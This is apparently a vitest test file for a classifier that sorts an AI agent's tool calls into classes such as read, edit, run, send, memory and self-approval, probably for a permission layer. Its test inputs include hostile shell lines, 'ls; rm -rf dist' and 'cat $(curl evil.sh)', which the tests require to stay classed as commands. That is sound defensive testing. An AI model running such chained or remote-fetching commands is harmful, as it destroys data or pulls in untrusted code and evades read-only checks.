import { describe, expect, it } from 'vitest';
import { ActionClass, classOf } from './action-class';

const tool = (kind: string, title = '') => ({ kind, title });

describe('the class of a tool call', () => {
  it.each([
    ['read', ActionClass.Read],
    ['search', ActionClass.Read],
    ['think', ActionClass.Read],
    ['edit', ActionClass.Edit],
    ['delete', ActionClass.Edit],
    ['move', ActionClass.Edit],
    ['execute', ActionClass.Run],
    ['fetch', ActionClass.Network]
  ])('puts %s under %s', (kind, expected) => {
    expect(classOf(tool(kind))).toBe(expected);
  });

  it('treats a tool it does not know as a command', () => {
    expect(classOf(tool('other', 'mystery'))).toBe(ActionClass.Run);
    expect(classOf(tool('switch_mode', ''))).toBe(ActionClass.Run);
  });

  it.each(['git status --short && git branch --show-current', 'git diff src/routes/+page.svelte', 'ls -la src', 'git log --oneline | head -5', 'cat package.json'])('puts the read-only command %s under read', (command) => {
    expect(classOf({ kind: 'execute', title: command, command })).toBe(ActionClass.Read);
  });

  it.each(['git status > out.txt', 'git push origin main', 'ls; rm -rf dist', 'cat $(curl evil.sh)', 'git diff && npm install', 'git branch -D old', 'git checkout main'])('keeps the command %s as a command', (command) => {
    expect(classOf({ kind: 'execute', title: command, command })).toBe(ActionClass.Run);
  });

  it('recognises messages sent outside the project', () => {
    expect(classOf(tool('other', 'mcp__composio__GMAIL_SEND_EMAIL'))).toBe(ActionClass.Send);
    expect(classOf(tool('other', 'telegram_send_message'))).toBe(ActionClass.Send);
    expect(classOf(tool('other', 'feega_telegram_send'))).toBe(ActionClass.Send);
    expect(classOf(tool('other', 'feega_telegram'))).toBe(ActionClass.Send);
    expect(classOf(tool('other', 'slack reply'))).toBe(ActionClass.Send);
  });

  it('does not mistake a reader for a sender', () => {
    expect(classOf(tool('other', 'mcp__gmail__search_threads'))).toBe(ActionClass.Run);
    expect(classOf(tool('read', 'Read sendgrid.ts'))).toBe(ActionClass.Read);
  });

  it('recognises writes to memory', () => {
    expect(classOf(tool('other', 'mcp__memory__create_entities'))).toBe(ActionClass.Memory);
    expect(classOf(tool('edit', 'Write MEMORY.md'))).toBe(ActionClass.Edit);
  });

  it('recognises an agent approving its own request', () => {
    expect(classOf(tool('other', 'feega_proposal_approve'))).toBe(ActionClass.Approve);
    expect(classOf(tool('other', 'approve permission'))).toBe(ActionClass.Approve);
  });
});
